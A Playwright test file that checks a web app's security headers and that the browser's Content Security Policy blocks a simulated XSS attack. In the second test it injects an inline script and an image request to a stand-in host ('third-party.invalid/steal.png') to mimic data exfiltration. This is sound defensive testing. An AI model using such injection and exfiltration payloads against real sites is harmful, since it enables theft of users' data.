// API-05 (#37): what a server really sends – Netlify in CI and in the nightly run, `vite preview` locally – and
// that the browser enforces it. The policy itself is checked in tests/unit/security-headers.test.ts.
import { headersFor } from '../../scripts/netlify-headers.mjs'
import { expect, test } from './fixtures.ts'
import { mockBank } from './support/mock-bank.ts'

const EXPECTED = headersFor(new URL('../../netlify.toml', import.meta.url).pathname, '/*')

test.describe('Security headers (API-05)', () => {
  test('the page, a deep link and a script file all carry the security headers of netlify.toml (API-05) @security @p1', async ({ request }) => {
    const page = await request.get('/')
    const script = /src="(\/assets\/[^"]+\.js)"/.exec(await page.text())?.[1]
    expect(script, 'the built page loads its script from /assets').toBeTruthy()
    for (const path of ['/', '/transactions/tx_aaaaaaaa_01', script!]) {
      const res = await request.get(path)
      expect(res.status(), path).toBe(200)
      for (const [name, value] of Object.entries(EXPECTED)) expect(res.headers()[name.toLowerCase()], `${path} ${name}`).toBe(value)
    }
  })

  test.describe('enforced by the browser', () => {
    // these tests provoke violations on purpose, so the suite's guard (fixtures.ts) is off here
    test.use({ cspGuard: false })

    test('an injected inline script does not run, and a third-party image is not loaded (API-05) @security @p1', async ({ page }) => {
      await mockBank(page, { loggedIn: true })
      const violations: string[] = []
      await page.exposeFunction('__qpSeen', (v: string) => violations.push(v))
      await page.addInitScript(() =>
        document.addEventListener('securitypolicyviolation', (e) => (window as unknown as { __qpSeen: (v: string) => void }).__qpSeen(e.violatedDirective)),
      )
      await page.goto('/')
      await expect(page.getByTestId('dashboard-screen')).toBeVisible()

      // what an XSS payload would try: run inline code, send data to another host
      const ran = await page.evaluate(() => {
        const script = document.createElement('script')
        script.textContent = 'window.__qpPwned = true'
        document.body.append(script)
        const img = new Image()
        img.src = 'https://third-party.invalid/steal.png?c=1'
        document.body.append(img)
        return (window as unknown as { __qpPwned?: boolean }).__qpPwned === true
      })
      expect(ran, 'the inline script was blocked').toBe(false)
      await expect.poll(() => violations.sort()).toEqual(['img-src', 'script-src-elem'])
    })
  })
})
